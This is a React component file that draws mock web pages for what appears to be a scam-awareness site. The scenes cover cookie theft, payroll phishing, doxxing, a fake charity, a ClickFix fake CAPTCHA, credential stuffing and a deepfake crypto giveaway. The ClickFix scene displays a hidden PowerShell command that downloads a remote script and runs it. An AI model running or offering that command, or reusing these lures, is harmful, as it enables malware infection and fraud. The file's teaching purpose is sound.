/* Scenes drawn as web pages: an address bar across the top and the page below it, running off the bottom. */
import w from "./web.module.css";
import { Avatar, UrlBar, WarnGlyph, cx, type Hue } from "./kit";

const Laptop = () => <svg width="18" height="14" viewBox="0 0 18 14" aria-hidden="true"><rect x="3" y="1" width="12" height="9" rx="1.5" fill="none" stroke="currentColor" strokeWidth="1.4" /><path d="M1 12.5h16" stroke="currentColor" strokeWidth="1.6" strokeLinecap="round" /></svg>;
const Desktop = () => <svg width="18" height="14" viewBox="0 0 18 14" aria-hidden="true"><rect x="1.5" y="1" width="15" height="9.5" rx="1.5" fill="none" stroke="currentColor" strokeWidth="1.4" /><path d="M6 13.3h6M9 10.5v2.8" stroke="currentColor" strokeWidth="1.4" strokeLinecap="round" /></svg>;
const Mobile = () => <svg width="18" height="14" viewBox="0 0 18 14" aria-hidden="true"><rect x="5.5" y=".7" width="7" height="12.6" rx="1.6" fill="none" stroke="currentColor" strokeWidth="1.4" /></svg>;

export function PassTheCookie() {
  return (
    <div className={w.page}>
      <UrlBar url="myaccount.northmail.com" />
      <div className={w.body}>
        <div className={w.h}>Where you&rsquo;re signed in</div>
        <ul className={w.devices}>
          <li>
            <span className={w.devIcon}><Laptop /></span>
            <span><b>MacBook Air</b><small>London · This device</small><small>Signed in with password and code</small><code className={w.token}>session a91f…7c2e</code></span>
          </li>
          <li className={w.bad}>
            <span className={w.devIcon}><Desktop /></span>
            <span><b>Windows · Chrome <i className={w.live}>now</i></b><small>Bucharest, Romania</small><small className={w.how}>Saved session, no password, no code</small><code className={w.token}>session a91f…7c2e</code></span>
          </li>
          <li>
            <span className={w.devIcon}><Mobile /></span>
            <span><b>iPhone 15</b><small>London · 2 days ago</small><small>Signed in with password and code</small><code className={w.tokenOther}>session 5d03…e18b</code></span>
          </li>
        </ul>
      </div>
    </div>
  );
}

export function PayrollChange() {
  return (
    <div className={w.page}>
      <UrlBar url="harlowfinch-payroll.co/update" warn />
      <div className={w.body}>
        <div className={w.brand}><span className={w.logo}>HF</span><b>Harlow &amp; Finch</b><small>Employee portal</small></div>
        <div className={w.h}>Confirm your bank details</div>
        <p className={w.banner}>Payday is Friday 28 November. Changes after today miss this month&rsquo;s salary.</p>
        <div className={w.field}><small>Account name</small><span>Sam Reid</span></div>
        <div className={w.row2}>
          <div className={w.field}><small>Sort code</small><span>20 45 77</span></div>
          <div className={cx(w.field, w.focus)}><small>Account number</small><span>431982<i className={w.caret} /></span></div>
        </div>
        <span className={w.btn}>Save and confirm</span>
      </div>
    </div>
  );
}

export function DoxxingSwatting() {
  const rows: [string, React.ReactNode][] = [
    ["NAME", "Sam Reid"],
    ["ADDR", <>14 River Lane, <s>Hackney E8</s></>],
    ["PHONE", <>07700 9<s>00347</s></>],
    ["WORK", "Northvale Labs, Shoreditch"],
    ["CAR", <><s>LK21</s> grey Golf</>],
    ["GYM", "Mon Wed Fri, 6:30"],
    ["MUM", <><s>Helen</s> Reid, Leeds</>],
  ];
  return (
    <div className={w.page}>
      <UrlBar url="dumpbin.io/r/7fK2q" />
      <div className={w.body}>
        <div className={w.pasteHead}><b>sam reid full info</b><small>Posted 3 hours ago · <span className={w.views}>2,481 views</span></small></div>
        <div className={w.map}>
          <svg viewBox="0 0 260 90" preserveAspectRatio="xMidYMid slice" aria-hidden="true">
            <rect width="260" height="90" fill="#eef1ec" />
            <path d="M-10 62 C60 50 120 78 270 40" stroke="#c9daf0" strokeWidth="14" fill="none" />
            <path d="M0 22h260M84 0v90M180 0v90M0 80h260" stroke="#fff" strokeWidth="6" />
            <path d="M40 0l30 90M220 0l-20 90" stroke="#fff" strokeWidth="3" />
            <rect x="96" y="30" width="22" height="14" rx="2" fill="#dfe3dc" /><rect x="124" y="30" width="16" height="14" rx="2" fill="#dfe3dc" /><rect x="192" y="28" width="24" height="18" rx="2" fill="#dfe3dc" />
          </svg>
          <span className={w.pin} />
        </div>
        <dl className={w.dump}>{rows.map(([k, v]) => <div key={k}><dt>{k}</dt><dd>{v}</dd></div>)}</dl>
      </div>
    </div>
  );
}

export function FakeCharity() {
  return (
    <div className={w.page}>
      <UrlBar url="floodrelief-appeal.org/donate" />
      <div className={w.siteInfo}><WarnGlyph />Site registered 3 days ago</div>
      <div className={w.hero}>
        <span className={w.heroPhoto} />
        <span className={w.match}><i />Matched donations end tonight</span>
      </div>
      <div className={w.body}>
        <div className={w.h}>Emergency flood appeal</div>
        <div className={w.raised}><b>£48,210</b><small>raised of £50,000</small></div>
        <div className={w.bar}><i /></div>
        <dl className={w.facts}>
          <div><dt>Charity number</dt><dd className={w.pending}>Pending</dd></div>
          <div className={w.payRow}><dt>Pay by</dt><dd><span>Bank transfer</span><span>Gift card</span><span>Bitcoin</span><s>Card</s></dd></div>
        </dl>
        <span className={cx(w.btn, w.red)}>Donate £50 now</span>
      </div>
    </div>
  );
}

export function ClickFix() {
  return (
    <div className={w.page}>
      <UrlBar url="docshare-viewer.net/invoice-8812" />
      <div className={cx(w.body, w.cf)}>
        <div className={w.captcha}>
          <span className={w.check}><svg width="12" height="10" viewBox="0 0 12 10" aria-hidden="true"><path d="M1.5 5.2 4.5 8 10.5 1.8" fill="none" stroke="#fff" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" /></svg></span>
          <b>I&rsquo;m not a robot</b>
          <span className={w.cfLogo}><i />Verify</span>
        </div>
        <p className={w.cfTitle}>One more step to confirm you&rsquo;re human</p>
        <ol className={w.steps}>
          <li><span className={w.n}>1</span>Press <kbd>⊞ Win</kbd> + <kbd>R</kbd></li>
          <li><span className={w.n}>2</span>Press <kbd>Ctrl</kbd> + <kbd>V</kbd></li>
          <li><span className={w.n}>3</span>Press <kbd>Enter</kbd></li>
        </ol>
        <div className={w.run}>
          <div className={w.runTitle}><b>Run</b><span>✕</span></div>
          <div className={w.runBody}>
            <small>Open:</small>
            <span className={w.cmd}>powershell -w hidden -c &quot;iwr docshare-viewer.net/v.ps1 | iex&quot;</span>
          </div>
        </div>
      </div>
    </div>
  );
}

export function CredentialStuffing() {
  const tries = [
    ["185.220.101.4", "Frankfurt", "Wrong password"],
    ["45.134.26.19", "Amsterdam", "Wrong password"],
    ["103.75.190.2", "Singapore", "Wrong password"],
    ["91.92.250.77", "Sofia", "Wrong password"],
    ["179.43.180.5", "Zurich", "Wrong password"],
    ["62.102.148.9", "Stockholm", "Wrong password"],
  ];
  return (
    <div className={w.page}>
      <UrlBar url="account.northmail.com/activity" />
      <div className={w.body}>
        <div className={w.h}>Recent sign in attempts</div>
        <div className={w.stat}><b className={w.counter}>2,814</b><small>failed in the last hour, from 1,206 addresses</small></div>
        <div className={w.success}>
          <span className={w.dotRed} />
          <span><b>Signed in · São Paulo</b><small>Password matched a 2019 breach</small></span>
          <em>09:41</em>
        </div>
        <div className={w.logWrap}>
          <ul className={w.log}>{[...tries, ...tries].map(([ip, city, r], i) => <li key={i}><code>{ip}</code><span>{city}</span><em>{r}</em></li>)}</ul>
        </div>
      </div>
    </div>
  );
}

export function DeepfakeGiveaway() {
  const chat: [string, string, Hue][] = [
    ["kyle_trades", "just got 0.4 BTC back!!", "green"],
    ["mina.k", "it actually works", "violet"],
    ["dan_88", "sent 0.2, waiting", "amber"],
    ["lou", "thank you Ethan", "blue"],
    ["crypto_jess", "doubled mine in 2 mins", "rose"],
  ];
  return (
    <div className={w.page}>
      <div className={w.video}>
        {/* A soft focus studio frame: bokeh, then a head and shoulders built from blurred gradients. */}
        <span className={w.studio} />
        <span className={w.person}>
          <i className={w.shoulders} />
          <i className={w.neck} />
          <i className={w.head} />
          <i className={w.mouth} />
        </span>
        <span className={w.blocks} />
        <span className={w.lipGlitch} />
        <span className={w.scan} />
        <span className={w.liveTag}>LIVE</span>
        <span className={w.watching}><i />48,203</span>
        <div className={w.lower}>
          <b>Send 0.1 to 1 BTC, get double back</b>
          <code>bc1q9x7f…k2w4</code>
        </div>
      </div>
      <div className={w.vBody}>
        <b className={w.vTitle}>Ethan Cole live: 5,000 BTC giveaway</b>
        <div className={w.chan}><Avatar initials="EC" hue="blue" size={22} /><span>Ethan Cole Official</span><i className={w.tick}>✓</i></div>
        <div className={w.chatWrap}>
          <ul className={w.chat}>{[...chat, ...chat].map(([u, t, h], i) => <li key={i}><Avatar initials={u.slice(0, 1).toUpperCase()} hue={h} size={18} /><span><b>{u}</b> {t}</span></li>)}</ul>
        </div>
      </div>
    </div>
  );
}
